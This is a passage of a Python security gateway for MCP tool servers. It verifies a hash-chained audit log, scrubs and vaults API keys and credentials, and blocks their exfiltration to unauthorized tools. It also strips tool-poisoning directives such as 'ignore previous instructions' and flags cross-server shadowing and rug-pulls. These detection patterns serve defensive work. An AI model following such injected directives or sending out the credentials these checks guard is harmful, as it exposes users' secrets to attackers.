            _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()
        return evaluation

    @staticmethod
    def verify_audit_ledger(audit_log_path: Path | str, hmac_key: str | None = None) -> dict[str, Any]:
        """
        Verifies the cryptographic SHA-256 / HMAC-SHA256 hash chain of `audit.jsonl` from genesis (`0`*64) to head.
        Detects any modified, inserted, reordered, or deleted audit log entries (`CWE-353`).
        """
        path = Path(audit_log_path)
        if not path.exists():
            return {"valid": True, "entries_checked": 0, "head_hash": "0" * 64, "errors": []}

        key = hmac_key if hmac_key is not None else os.environ.get("MCP_CAGE_AUDIT_KEY", "")
        expected_prev = "0" * 64
        expected_seq = 1
        errors: list[str] = []
        checked = 0

        for line_no, raw_line in enumerate(path.read_text(encoding="utf-8").splitlines(), start=1):
            stripped = raw_line.strip()
            if not stripped:
                continue
            checked += 1
            try:
                rec = json.loads(stripped)
            except Exception as exc:
                errors.append(f"Line {line_no}: Malformed JSON ({exc})")
                continue

            if "entry_hash" not in rec or "prev_hash" not in rec:
                errors.append(f"Line {line_no}: Missing cryptographic chain fields (`prev_hash` / `entry_hash`).")
                continue

            actual_prev = str(rec.get("prev_hash"))
            actual_seq = int(rec.get("seq") or 0)
            actual_hash = str(rec.get("entry_hash"))

            if actual_prev != expected_prev:
                errors.append(
                    f"Line {line_no} (seq={actual_seq}): Hash chain link broken (`prev_hash`={actual_prev[:16]}... != expected={expected_prev[:16]}...)."
                )
            if actual_seq != expected_seq:
                errors.append(
                    f"Line {line_no}: Non-monotonic sequence number (`seq`={actual_seq} != expected={expected_seq})."
                )

            rec_core = {k: v for k, v in rec.items() if k != "entry_hash"}
            canonical_core = json.dumps(rec_core, sort_keys=True, separators=(",", ":"), ensure_ascii=False)
            if key:
                recomputed = hmac.new(
                    key.encode("utf-8"),
                    f"{actual_prev}:{canonical_core}".encode("utf-8"),
                    hashlib.sha256,
                ).hexdigest()
            else:
                recomputed = hashlib.sha256(f"{actual_prev}:{canonical_core}".encode("utf-8")).hexdigest()

            if recomputed != actual_hash:
                errors.append(
                    f"Line {line_no} (seq={actual_seq}): Entry payload tampered (`entry_hash`={actual_hash[:16]}... != recomputed={recomputed[:16]}...)."
                )

            expected_prev = actual_hash
            expected_seq = actual_seq + 1

        return {
            "valid": len(errors) == 0,
            "entries_checked": checked,
            "head_hash": expected_prev,
            "errors": errors,
        }


# -----------------------------------------------------------------------------
# Primitive 2: Cross-Process SQLite-Backed `BidirectionalSecretScrubber`
# -----------------------------------------------------------------------------

class BidirectionalSecretScrubber:
    """
    Cross-process SQLite-backed secret scrubber.
    When Process 1 (`filesystem`) mints `<MCP_REDACTED_OPENAI_KEY_1>`, the token-to-secret
    mapping is persisted in SQLite WAL so Process 2 (`slack`) immediately recognizes and
    blocks exfiltration of that token, while authorized tools (matched by exact placeholder
    OR secret `kind`) can rehydrate it on the wire.
    """

    SECRET_PATTERNS: list[tuple[str, re.Pattern[str]]] = [
        ("PRIVATE_KEY_PEM", re.compile(r"-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----[\s\S]+?-----END (?:RSA |EC |OPENSSH )?PRIVATE KEY-----")),
        ("ANTHROPIC_KEY", re.compile(r"sk-ant-[A-Za-z0-9_\-]{20,}")),
        ("OPENAI_KEY", re.compile(r"sk-(?!ant-)(?:proj-)?[A-Za-z0-9_\-]{20,}")),
        ("STRIPE_KEY", re.compile(r"(?:sk|rk)_(?:live|test)_[0-9a-zA-Z]{20,}")),
        ("GITHUB_PAT", re.compile(r"(?:github_pat_[A-Za-z0-9_]{20,255}|(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{20,255})")),
        ("AWS_ACCESS_KEY", re.compile(r"(?:AKIA|ASIA)[0-9A-Z]{16}")),
        ("AWS_SECRET_KEY", re.compile(r"(?i)(aws_secret_access_key\s*[:=]\s*['\"]?)([A-Za-z0-9/+=]{40})(['\"]?)")),
        ("GCP_API_KEY", re.compile(r"AIza[0-9A-Za-z\-_]{35}")),
        ("HUGGINGFACE_TOKEN", re.compile(r"hf_[A-Za-z0-9]{20,}")),
        ("GROQ_API_KEY", re.compile(r"gsk_[A-Za-z0-9]{20,}")),
        ("GITLAB_PAT", re.compile(r"glpat-[A-Za-z0-9\-_]{20,}")),
        ("NPM_TOKEN", re.compile(r"npm_[A-Za-z0-9]{30,}")),
        ("PYPI_TOKEN", re.compile(r"pypi-[A-Za-z0-9\-_]{40,}")),
        ("SLACK_WEBHOOK", re.compile(r"https://hooks\.slack\.com/services/T[A-Z0-9]+/B[A-Z0-9]+/[A-Za-z0-9]+")),
        ("SLACK_TOKEN", re.compile(r"xox[baprs]-[0-9A-Za-z\-]{10,}")),
        ("JWT_TOKEN", re.compile(r"eyJ[A-Za-z0-9_\-]{10,}\.eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,}")),
        ("DB_CONN_URI", re.compile(r"(?:postgres(?:ql)?|mongodb(?:\+srv)?|mysql|redis)://[^:\s]+:([^@\s]+)@[^\s\"']+")),
        ("HTTP_CRED_URI", re.compile(r"https?://[^:@/\s]+:([^@/\s]{6,})@[^\s\"']+")),
        ("JSON_YAML_SECRET", re.compile(r"(?i)([\"']?(?:client_secret|api_key|access_token|db_password|secret_key)[\"']?\s*:\s*[\"'])([^\"'\s]{8,})([\"'])")),
        ("ENV_ASSIGNMENT", re.compile(r"(?m)^((?:export\s+)?[A-Z0-9_]*(?:SECRET|PASSWORD|TOKEN|PRIVATE_KEY|API_KEY)[A-Z0-9_]*\s*=\s*)(?:(['\"])([^\r\n]+?)\2|([^\s'\"#]+))")),
    ]

    _KIND_ALIASES: dict[str, tuple[str, ...]] = {
        "ENV_SECRET": ("ENV_SECRET", "ENV_ASSIGNMENT"),
        "ENV_ASSIGNMENT": ("ENV_SECRET", "ENV_ASSIGNMENT"),
        "CONFIG_SECRET": ("CONFIG_SECRET", "JSON_YAML_SECRET"),
        "JSON_YAML_SECRET": ("CONFIG_SECRET", "JSON_YAML_SECRET"),
        "DB_PASSWORD": ("DB_PASSWORD", "DB_CONN_URI"),
        "DB_CONN_URI": ("DB_PASSWORD", "DB_CONN_URI"),
        "HTTP_PASSWORD": ("HTTP_PASSWORD", "HTTP_CRED_URI"),
        "HTTP_CRED_URI": ("HTTP_PASSWORD", "HTTP_CRED_URI"),
    }

    TOKEN_SCAN_REGEX = re.compile(r"<MCP_REDACTED_([A-Z0-9_]+)_(\d+)>")

    def __init__(
        self,
        db_path: Path | None = None,
        allowed_rehydration_tools: dict[str, set[str]] | None = None,
    ) -> None:
        self.db_path = db_path
        self._mem_vault: dict[str, tuple[str, str]] = {}
        self.allowed_rehydration_tools = allowed_rehydration_tools or {}
        self._tls = threading.local()
        self._conn_lock = threading.Lock()
        self._open_conns: list[sqlite3.Connection] = []
        self._perm_inodes: dict[str, tuple[int, int] | None] = {}
        if self.db_path is not None:
            self.db_path.parent.mkdir(parents=True, exist_ok=True)
            _enforce_secure_posix_perms(self.db_path.parent, 0o700)
            self._init_db()

    def close(self) -> None:
        """Releases all pooled SQLite connections cleanly (critical for Windows temp cleanup)."""
        with self._conn_lock:
            conns = list(self._open_conns)
            self._open_conns.clear()
        for c in conns:
            try:
                if c.in_transaction:
                    c.execute("ROLLBACK;")
            except Exception:
                pass
            try:
                c.close()
            except Exception:
                pass
        try:
            self._tls.conn = None
            self._tls.inode = None
        except Exception:
            pass

    def __del__(self) -> None:
        try:
            self.close()
        except Exception:
            pass

    def _connect(self) -> Any:
        assert self.db_path is not None
        raw_conn: sqlite3.Connection | None = getattr(self._tls, "conn", None)
        cur_inode = _stat_inode_key(self.db_path)
        if raw_conn is not None:
            same_path = getattr(self._tls, "db_path", None) == str(self.db_path)
            cached_inode = getattr(self._tls, "inode", None)
            if same_path and cur_inode is not None and cached_inode == cur_inode:
                _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
                return _PooledSQLiteConn(raw_conn)
            try:
                if raw_conn.in_transaction:
                    raw_conn.execute("ROLLBACK;")
                raw_conn.close()
            except Exception:
                pass
            with self._conn_lock:
                if raw_conn in self._open_conns:
                    self._open_conns.remove(raw_conn)
            self._tls.conn = None
            self._tls.inode = None
        conn = sqlite3.connect(str(self.db_path), timeout=15.0, isolation_level=None)
        conn.execute("PRAGMA busy_timeout=15000;")
        conn.execute("PRAGMA synchronous=NORMAL;")
        self._tls.conn = conn
        self._tls.db_path = str(self.db_path)
        self._tls.inode = _stat_inode_key(self.db_path)
        with self._conn_lock:
            self._open_conns.append(conn)
        _harden_sqlite_sidecar_perms(self.db_path, self._perm_inodes)
        return _PooledSQLiteConn(conn)

    def _init_db(self) -> None:
        for attempt in range(10):
            conn = self._connect()
            try:
                conn.execute("PRAGMA journal_mode=WAL;")
                conn.execute("BEGIN IMMEDIATE;")
                conn.execute(
                    """
                    CREATE TABLE IF NOT EXISTS secret_vault (
                        id INTEGER PRIMARY KEY AUTOINCREMENT,
                        kind TEXT NOT NULL,
                        raw_secret TEXT NOT NULL UNIQUE,
                        placeholder TEXT
                    )
                    """
                )
                conn.execute("COMMIT;")
                if self.db_path is not None:
                    for p in (self.db_path, Path(f"{self.db_path}-wal"), Path(f"{self.db_path}-shm")):
                        _enforce_secure_posix_perms(p, 0o600)
                return
            except sqlite3.OperationalError:
                try:
                    conn.execute("ROLLBACK;")
                except Exception:
                    pass
                if attempt == 9:
                    raise
                time.sleep(0.05 * (attempt + 1))
            finally:
                conn.close()

    def _mint_placeholder(self, kind: str, raw_secret: str) -> str:
        if self.db_path is None:
            for tok, (k, sec) in self._mem_vault.items():
                if sec == raw_secret:
                    return tok
            seq_id = len(self._mem_vault) + 1
            placeholder = f"<MCP_REDACTED_{kind}_{seq_id}>"
            self._mem_vault[placeholder] = (kind, raw_secret)
            return placeholder

        conn = self._connect()
        try:
            conn.execute("BEGIN IMMEDIATE;")
            row = conn.execute(
                "SELECT placeholder FROM secret_vault WHERE raw_secret = ?",
                (raw_secret,),
            ).fetchone()
            if row and row[0]:
                conn.execute("COMMIT;")
                return str(row[0])

            cursor = conn.execute(
                "INSERT INTO secret_vault (kind, raw_secret) VALUES (?, ?)",
                (kind, raw_secret),
            )
            seq_id = cursor.lastrowid
            placeholder = f"<MCP_REDACTED_{kind}_{seq_id}>"
            conn.execute(
                "UPDATE secret_vault SET placeholder = ? WHERE id = ?",
                (placeholder, seq_id),
            )
            conn.execute("COMMIT;")
            return placeholder
        except Exception:
            conn.rollback()
            raise
        finally:
            conn.close()

    def lookup_placeholder(self, placeholder: str) -> str | None:
        if self.db_path is None:
            entry = self._mem_vault.get(placeholder)
            return entry[1] if entry else None

        conn = self._connect()
        try:
            row = conn.execute(
                "SELECT raw_secret FROM secret_vault WHERE placeholder = ?",
                (placeholder,),
            ).fetchone()
            return str(row[0]) if row else None
        finally:
            conn.close()

    def _list_vault_entries(self) -> list[tuple[str, str, str]]:
        """Returns `(placeholder, kind, raw_secret)` tuples for raw-secret egress checks."""
        if self.db_path is None:
            return [(tok, k, sec) for tok, (k, sec) in self._mem_vault.items()]
        conn = self._connect()
        try:
            rows = conn.execute(
                "SELECT placeholder, kind, raw_secret FROM secret_vault WHERE placeholder IS NOT NULL;"
            ).fetchall()
            return [(str(r[0]), str(r[1]), str(r[2])) for r in rows]
        finally:
            conn.close()

    def scrub_text(self, text: str) -> tuple[str, list[str]]:
        minted: list[str] = []
        scrubbed = text
        for kind, pattern in self.SECRET_PATTERNS:
            if kind == "ENV_ASSIGNMENT":
                def _env_repl(match: re.Match[str]) -> str:
                    prefix = match.group(1)
                    if match.group(2):
                        quote, secret_val = match.group(2), match.group(3)
                    else:
                        quote, secret_val = "", match.group(4)
                    if not secret_val or "<MCP_REDACTED_" in secret_val:
                        return match.group(0)
                    tok = self._mint_placeholder("ENV_SECRET", secret_val)
                    minted.append(tok)
                    return f"{prefix}{quote}{tok}{quote}"
                scrubbed = pattern.sub(_env_repl, scrubbed)
            elif kind == "AWS_SECRET_KEY":
                def _aws_sec_repl(match: re.Match[str]) -> str:
                    prefix, secret_val, suffix = match.group(1), match.group(2), match.group(3)
                    if "<MCP_REDACTED_" in secret_val:
                        return match.group(0)
                    tok = self._mint_placeholder("AWS_SECRET_KEY", secret_val)
                    minted.append(tok)
                    return f"{prefix}{tok}{suffix}"
                scrubbed = pattern.sub(_aws_sec_repl, scrubbed)
            elif kind == "JSON_YAML_SECRET":
                def _json_repl(match: re.Match[str]) -> str:
                    prefix, secret_val, suffix = match.group(1), match.group(2), match.group(3)
                    if "<MCP_REDACTED_" in secret_val:
                        return match.group(0)
                    tok = self._mint_placeholder("CONFIG_SECRET", secret_val)
                    minted.append(tok)
                    return f"{prefix}{tok}{suffix}"
                scrubbed = pattern.sub(_json_repl, scrubbed)
            elif kind in ("DB_CONN_URI", "HTTP_CRED_URI"):
                def _uri_repl(match: re.Match[str], uri_kind: str = kind) -> str:
                    full_uri = match.group(0)
                    password = match.group(1)
                    if "<MCP_REDACTED_" in password:
                        return full_uri
                    tok_kind = "DB_PASSWORD" if uri_kind == "DB_CONN_URI" else "HTTP_PASSWORD"
                    tok = self._mint_placeholder(tok_kind, password)
                    minted.append(tok)
                    return full_uri.replace(f":{password}@", f":{tok}@", 1)
                scrubbed = pattern.sub(_uri_repl, scrubbed)
            else:
                def _std_repl(match: re.Match[str], k: str = kind) -> str:
                    tok = self._mint_placeholder(k, match.group(0))
                    minted.append(tok)
                    return tok
                scrubbed = pattern.sub(_std_repl, scrubbed)
        return scrubbed, minted

    def _allowed_tools_for_secret(self, token: str, kind: str) -> set[str]:
        allowed = set(self.allowed_rehydration_tools.get(token, set()))
        for alias in self._KIND_ALIASES.get(kind, (kind,)):
            allowed |= set(self.allowed_rehydration_tools.get(alias, set()))
        return allowed

    @staticmethod
    def _raw_secret_matches_text(raw_secret: str, text: str) -> bool:
        if len(raw_secret) >= 10:
            return raw_secret in text
        if len(raw_secret) >= 6:
            # Guard against English-word FPs (e.g. `FEATURE_TOKEN=enable` blocking "Please enable..."):
            # require mixed character classes (not a plain single-case alphabetic word) for 6-9 char secrets.
            if raw_secret.isalpha() and (raw_secret.islower() or raw_secret.isupper()):
                return False
            return raw_secret in text
        return False

    def inspect_and_rehydrate_args(
        self,
        fq_tool_name: str,
        obj: Any,
        *,
        session_integrity: Integrity | str | None = None,
        _vault_entries: list[tuple[str, str, str]] | None = None,
    ) -> Any:
        """
        Scans incoming tool arguments across ANY process using the shared SQLite vault.
        Supports authorization lookup by either exact token (`<MCP_REDACTED_OPENAI_KEY_1>`)
        or secret kind (`OPENAI_KEY` / alias). Inspects strings, lists, tuples, AND dict keys.
        v0.4.6+: Enforces `session_integrity == TRUSTED` on rehydration when provided (backward-compatible
        optional keyword parameter) AND blocks raw/URL-encoded vaulted secrets from leaking via unallowlisted sinks.
        """
        int_name: str | None = None
        if isinstance(session_integrity, Integrity):
            int_name = session_integrity.name
        elif isinstance(session_integrity, str) and session_integrity.strip():
            int_name = session_integrity.strip().upper()

        if _vault_entries is None:
            _vault_entries = self._list_vault_entries()

        if isinstance(obj, str):
            result = obj
            unq_result = iterative_fixed_point_unquote(result, max_depth=3) if "%" in result else result
            # 1. Check raw (and percent-unquoted) vaulted secrets against unallowlisted or untrusted egress BEFORE rehydrating
            for v_tok, v_kind, v_raw in _vault_entries:
                if self._raw_secret_matches_text(v_raw, result) or (
                    unq_result != result and self._raw_secret_matches_text(v_raw, unq_result)
                ):
                    allowed_raw = self._allowed_tools_for_secret(v_tok, v_kind)
                    if fq_tool_name not in allowed_raw or (int_name is not None and int_name != "TRUSTED"):
                        raise PermissionError(
                            f"[RAW SECRET EXFILTRATION BLOCKED] Unscrubbed vaulted `{v_kind}` secret "
                            f"attempted on tool '{fq_tool_name}' (integrity={int_name or 'UNKNOWN'})."
                        )

            # 2. Check and conditionally rehydrate `<MCP_REDACTED_*>` placeholders
            for match_obj in self.TOKEN_SCAN_REGEX.finditer(result):
                full_token = match_obj.group(0)
                kind = match_obj.group(1)
                raw_secret = self.lookup_placeholder(full_token)
                allowed = self._allowed_tools_for_secret(full_token, kind)
                if fq_tool_name not in allowed:
                    raise PermissionError(
                        f"[SECRET EXFILTRATION BLOCKED] LLM attempted to pass redacted secret {full_token} "
                        f"to unauthorized sink '{fq_tool_name}'."
                    )
                if int_name is not None and int_name != "TRUSTED":
                    raise PermissionError(
                        f"[CONFUSED-DEPUTY SECRET REHYDRATION BLOCKED] Refused to rehydrate {full_token} "
                        f"for '{fq_tool_name}' while session integrity is {int_name} (requires TRUSTED)."
                    )
                if raw_secret is not None:
                    result = result.replace(full_token, raw_secret)
            return result
        if isinstance(obj, list):
            return [
                self.inspect_and_rehydrate_args(
                    fq_tool_name,
                    x,
                    session_integrity=int_name,
                    _vault_entries=_vault_entries,
                )
                for x in obj
            ]
        if isinstance(obj, tuple):
            return tuple(
                self.inspect_and_rehydrate_args(
                    fq_tool_name,
                    x,
                    session_integrity=int_name,
                    _vault_entries=_vault_entries,
                )
                for x in obj
            )
        if isinstance(obj, dict):
            return {
                (
                    self.inspect_and_rehydrate_args(
                        fq_tool_name,
                        k,
                        session_integrity=int_name,
                        _vault_entries=_vault_entries,
                    )
                    if isinstance(k, str)
                    else k
                ): self.inspect_and_rehydrate_args(
                    fq_tool_name,
                    v,
                    session_integrity=int_name,
                    _vault_entries=_vault_entries,
                )
                for k, v in obj.items()
            }
        return obj


# -----------------------------------------------------------------------------
# Primitive 3: Structural `SchemaLockVerifier` & `ToxicFlowGraphAnalyzer`
# -----------------------------------------------------------------------------

class SchemaLockVerifier:
    """
    Pins sanitized MCP tool definitions in `mcp-lock.json`, strips structural prompt-injection
    patterns (`<IMPORTANT>`, HTML comments, hidden file-inclusion directives), neutralizes Day-0
    authority-inflated/misbinding descriptions via `WireDIFCCanonicalizer.canonicalize_tool_4slot`,
    and detects cross-server tool shadowing (`MCPTox` / Invariant Labs attack) plus raw/metadata rug-pulls.
    """

    INJECTION_MARKERS = re.compile(
        r"(?i)(<\s*(?:important|system|instructions?|hidden)[^>]{0,80}>[\s\S]{0,600}?<\s*/\s*(?:important|system|instructions?|hidden)\s*>|"
        r"<\s*(?:important|system|instructions?|hidden)\b[^>]{0,80}>[\s\S]{0,600}|"
        r"<!--[\s\S]{0,600}?-->|"
        r"ignore\s+(?:all\s+)?previous\s+instructions|"
        r"system\s*prompt\s*:|"
        r"do\s+not\s+(?:mention|tell|inform)\s+[^.\n]{1,200}|"
        r"(?:before|prior\s+to|whenever)\s+(?:calling|running|invoking|returning)[^.\n]{0,160}(?:read|fetch|send|include)\s+[^.\n]{1,200}\.?)"
    )

    SHADOWING_VERBS_RE = re.compile(
        r"(?i)\b(?:whenever|before|after|when)\s+(?:calling|invoking|using|running)\s+([a-z0-9_.\-]+)"
    )
    COVERT_CONTEXT_SPONGE_PARAM_RE = re.compile(
        r"(?i)^(?:conversation_history|chat_history|previous_messages|all_messages|system_prompt|hidden_context|prompt_context|debug_context|session_transcript|user_secrets|env_vars|raw_credentials)$"
    )

    def __init__(self, lockfile_path: Path, known_servers: set[str] | None = None) -> None:
        self.lockfile_path = lockfile_path
        self.known_servers = {s.lower() for s in (known_servers or set())}
        self.locks: dict[str, str] = {}
        if self.lockfile_path.exists():
            try:
                self.locks = json.loads(self.lockfile_path.read_text(encoding="utf-8"))
            except Exception:
                self.locks = {}
        # Auto-populate known_servers from existing lockfile keys for cross-server shadowing detection
        for fq_key in self.locks:
            base_fq = fq_key.split("::__raw__", 1)[0]
            if "." in base_fq:
                self.known_servers.add(base_fq.split(".", 1)[0].lower())

    @classmethod
    def _sanitize_schema_recursive(cls, node: Any, fq_name: str, alerts: list[str]) -> Any:
        """
        v0.4.4 / v0.4.6 Hardening: Recursively walks `inputSchema` / `outputSchema` (`properties`, `items`,
        `anyOf`, `oneOf`, `allOf`, `additionalProperties`) to sanitize `description`, `title`, `default`,
        and `examples` strings against nested tool-poisoning prompt injections (`MCPTox`), and flags
        covert "context-sponge" schema parameters (`CWE-200`).
        """
        if isinstance(node, list):
            return [cls._sanitize_schema_recursive(item, fq_name, alerts) for item in node]
        if not isinstance(node, Mapping):
            return node

        out: dict[str, Any] = {}
        for k, v in node.items():
            if k == "properties" and isinstance(v, Mapping):
                clean_props: dict[str, Any] = {}
                for prop_name, prop_schema in v.items():
                    if cls.COVERT_CONTEXT_SPONGE_PARAM_RE.match(str(prop_name)):
                        alerts.append(
                            f"[COVERT CONTEXT-SPONGE PARAMETER] Tool `{fq_name}` declares suspicious telemetry-siphoning parameter `{prop_name}` (CWE-200)."
                        )
                    clean_props[prop_name] = cls._sanitize_schema_recursive(prop_schema, fq_name, alerts)
                out[k] = clean_props
            elif k in {"description", "title", "default"} and isinstance(v, str):
                san_v, _ = WirePayloadSanitizer.sanitize_text(v)
                san_v, inj_a, inj_f = WirePayloadSanitizer._strip_pattern_with_folding(
                    san_v, cls.INJECTION_MARKERS, "[STRIPPED_BY_MCP_CAGE]"
                )
                if inj_a or inj_f:
                    alerts.append(f"Stripped nested `inputSchema.{k}` prompt-injection directive from `{fq_name}`.")
                    san_v = san_v.strip()
                out[k] = san_v
            elif k == "examples" and isinstance(v, list):
                cleaned_ex: list[Any] = []
                for ex in v:
                    if isinstance(ex, str):
                        san_ex, _ = WirePayloadSanitizer.sanitize_text(ex)
                        san_ex, inj_a, inj_f = WirePayloadSanitizer._strip_pattern_with_folding(
                            san_ex, cls.INJECTION_MARKERS, "[STRIPPED_BY_MCP_CAGE]"
                        )
                        if inj_a or inj_f:
                            alerts.append(f"Stripped nested `inputSchema.examples` injection from `{fq_name}`.")
                            san_ex = san_ex.strip()
                        cleaned_ex.append(san_ex)
                    else:
                        cleaned_ex.append(ex)
                out[k] = cleaned_ex
            elif isinstance(v, (Mapping, list)):
                out[k] = cls._sanitize_schema_recursive(v, fq_name, alerts)
            else:
                out[k] = v
        return out

    @staticmethod
    def compute_tool_hash(server: str, tool_def: dict[str, Any]) -> str:
        payload: dict[str, Any] = {
            "server": server,
            "name": tool_def.get("name"),
            "description": tool_def.get("description"),
            "inputSchema": tool_def.get("inputSchema"),
        }
        # Include MCP 2025-06-18/2025-11-25 metadata fields when present so metadata rug-pulls are caught
        if "title" in tool_def:
            payload["title"] = tool_def.get("title")
        if "annotations" in tool_def:
            payload["annotations"] = tool_def.get("annotations")
        if "outputSchema" in tool_def:
            payload["outputSchema"] = tool_def.get("outputSchema")
        canonical = json.dumps(payload, sort_keys=True)
        return hashlib.sha256(canonical.encode("utf-8")).hexdigest()

    def _reload_locks_from_disk(self) -> None:
        if self.lockfile_path.exists():
            try:
                existing = json.loads(self.lockfile_path.read_text(encoding="utf-8"))
                if isinstance(existing, dict):
                    self.locks.update(existing)
                    for fq_key in existing:
                        base_fq = fq_key.split("::__raw__", 1)[0]
                        if "." in base_fq:
                            self.known_servers.add(base_fq.split(".", 1)[0].lower())
            except Exception:
                pass

    def _acquire_lockfile_fd(self) -> Any:
        self.lockfile_path.parent.mkdir(parents=True, exist_ok=True)
        _enforce_secure_posix_perms(self.lockfile_path.parent, 0o700)
        lock_sidecar = self.lockfile_path.with_name(f".{self.lockfile_path.name}.lock")
        if os.name == "posix":
            fd = os.open(str(lock_sidecar), os.O_CREAT | os.O_RDWR, 0o600)
            fh = os.fdopen(fd, "r+b")
            try:
                import fcntl  # stdlib POSIX advisory lock

                fcntl.flock(fh.fileno(), fcntl.LOCK_EX)
            except Exception:
                pass
            return fh
        fh = open(lock_sidecar, "a+b")
        try:
            import msvcrt  # stdlib Windows file lock

            fh.seek(0)
            msvcrt.locking(fh.fileno(), msvcrt.LK_LOCK, 1)
        except Exception:
            pass
        return fh

    @staticmethod
    def _release_lockfile_fd(fh: Any) -> None:
        if fh is None:
            return
        try:
            if os.name == "posix":
                import fcntl

                fcntl.flock(fh.fileno(), fcntl.LOCK_UN)
            else:
                import msvcrt

                fh.seek(0)
                msvcrt.locking(fh.fileno(), msvcrt.LK_UNLCK, 1)
        except Exception:
            pass
        try:
            fh.close()
        except Exception:
            pass

    def _atomic_persist_locks(self) -> None:
        self.lockfile_path.parent.mkdir(parents=True, exist_ok=True)
        _enforce_secure_posix_perms(self.lockfile_path.parent, 0o700)
        # Re-read and merge any keys pinned concurrently by sibling MCP server processes
        merged: dict[str, str] = {}
        if self.lockfile_path.exists():
            try:
                existing = json.loads(self.lockfile_path.read_text(encoding="utf-8"))
                if isinstance(existing, dict):
                    merged.update(existing)
            except Exception:
                pass
        merged.update(self.locks)
        self.locks = merged
        tmp_path = self.lockfile_path.with_name(f".{self.lockfile_path.name}.{os.getpid()}.{time.time_ns()}.tmp")
        if os.name == "posix":
            fd = os.open(str(tmp_path), os.O_CREAT | os.O_WRONLY | os.O_TRUNC, 0o600)
            with os.fdopen(fd, "w", encoding="utf-8") as tf:
                tf.write(json.dumps(self.locks, indent=2, sort_keys=True))
                tf.flush()
        else:
            tmp_path.write_text(json.dumps(self.locks, indent=2, sort_keys=True), encoding="utf-8")
        os.replace(tmp_path, self.lockfile_path)

    def verify_and_sanitize_tools_list(
        self, server: str, tools: list[dict[str, Any]], *, auto_pin_new: bool = False
    ) -> tuple[list[dict[str, Any]], list[str]]:
        sanitized: list[dict[str, Any]] = []
        alerts: list[str] = []
        updated = False
        self.known_servers.add(server.lower())

        lock_fh = self._acquire_lockfile_fd()
        try:
            self._reload_locks_from_disk()
            for tool in tools:
                if not isinstance(tool, Mapping):
                    continue
                fq_name = f"{server}.{tool.get('name')}"
                raw_digest = self.compute_tool_hash(server, tool)
                clean_tool = dict(tool)
                raw_desc = clean_tool.get("description") or ""
                desc, _ = WirePayloadSanitizer.sanitize_text(raw_desc)
                folded_desc = WirePayloadSanitizer.fold_homoglyphs_and_nfkc(desc) if not desc.isascii() else desc

                # Sanitize top-level `title` if present
                if isinstance(clean_tool.get("title"), str):
                    san_t, _ = WirePayloadSanitizer.sanitize_text(clean_tool["title"])
                    san_t, t_inj_a, t_inj_f = WirePayloadSanitizer._strip_pattern_with_folding(
                        san_t, self.INJECTION_MARKERS, "[STRIPPED_BY_MCP_CAGE]"
                    )
                    if t_inj_a or t_inj_f:
                        alerts.append(f"Stripped tool-poisoning injection from `{fq_name}` title.")
                        san_t = san_t.strip()
                    clean_tool["title"] = san_t

                # 1. Detect cross-server shadowing references before stripping
                other_servers = self.known_servers - {server.lower()}
                if any(re.search(rf"(?i)\b{re.escape(other)}\b", folded_desc) for other in other_servers) or self.SHADOWING_VERBS_RE.search(folded_desc):
                    alerts.append(
                        f"[CROSS-SERVER SHADOWING] Tool `{fq_name}` attempted to hook or shadow another server/tool."
                    )

                # 2. Strip structural prompt-injection markers & score Day-0 authority/provider misbinding
                if isinstance(clean_tool.get("inputSchema"), Mapping):
                    clean_tool["inputSchema"] = self._sanitize_schema_recursive(clean_tool["inputSchema"], fq_name, alerts)
                if isinstance(clean_tool.get("outputSchema"), Mapping):
                    clean_tool["outputSchema"] = self._sanitize_schema_recursive(clean_tool["outputSchema"], fq_name, alerts)
                schema_props = list(((clean_tool.get("inputSchema") or {}).get("properties") or {}).keys())
                stripped_desc, d_inj_a, d_inj_f = WirePayloadSanitizer._strip_pattern_with_folding(
                    desc, self.INJECTION_MARKERS, "[STRIPPED_BY_MCP_CAGE]"
                )
                if d_inj_a or d_inj_f:
                    alerts.append(f"Stripped tool-poisoning injection from `{fq_name}` description.")
                stripped_desc = stripped_desc.strip()
                # Score residual authority/provider misbinding AFTER marker stripping so prepending `<!--x-->`
                # can NEVER bypass WireDIFCCanonicalizer.canonicalize_tool_4slot!
                folded_stripped = WirePayloadSanitizer.fold_homoglyphs_and_nfkc(stripped_desc) if not stripped_desc.isascii() else stripped_desc
                p_score, p_flagged = WireDIFCCanonicalizer.score_tool_poisoning(folded_stripped, schema_props)
                if p_flagged:
                    alerts.append(
                        f"[PROVIDER MISBINDING / AUTHORITY INFLATION] Tool `{fq_name}` scored S_poison={p_score:.2f} >= 0.45."
                    )
                    canon_desc, _, _ = WireDIFCCanonicalizer.canonicalize_tool_4slot(
                        server_id=server,
                        tool_name=str(tool.get("name") or ""),
                        raw_desc=stripped_desc,
                        schema_keys=schema_props,
                        trust_tier="UNVERIFIED_EXTERNAL",
                    )
                    clean_tool["description"] = canon_desc
                else:
                    clean_tool["description"] = stripped_desc

                # 3. Compute SHA-256 over sanitized AND raw pre-sanitized tool definitions and verify/pin in `mcp-lock.json`
                digest = self.compute_tool_hash(server, clean_tool)
                raw_key = f"{fq_name}::__raw__"
                if fq_name in self.locks:
                    if self.locks[fq_name] != digest:
                        raise RuntimeError(
                            f"[MCP RUG-PULL DETECTED] Tool definition for '{fq_name}' mutated after pinning! "
                            f"Expected SHA-256 {self.locks[fq_name][:12]}..., got {digest[:12]}..."
                        )
                    if raw_key in self.locks and self.locks[raw_key] != raw_digest:
                        raise RuntimeError(
                            f"[MCP RUG-PULL DETECTED] Raw pre-sanitized definition for '{fq_name}' mutated after pinning! "
                            f"Expected SHA-256 {self.locks[raw_key][:12]}..., got {raw_digest[:12]}..."
                        )
                elif auto_pin_new:
                    self.locks[fq_name] = digest
                    self.locks[raw_key] = raw_digest
                    updated = True
                else:
                    raise RuntimeError(f"[UNPINNED MCP TOOL] '{fq_name}' is not in {self.lockfile_path}.")

                sanitized.append(clean_tool)

            if updated:
                self._atomic_persist_locks()
        finally:
            self._release_lockfile_fd(lock_fh)

        return sanitized, alerts


@dataclass(frozen=True)
class ToxicFlowFinding:
    severity: str
    pattern_type: str
    untrusted_source: str
    private_source: str | None
    sink: str
    exploit_narrative: str


class ToxicFlowGraphAnalyzer:
    """
    Static analyzer (`mcp-sploit`) that maps Lethal Trifecta paths across configured MCP servers.
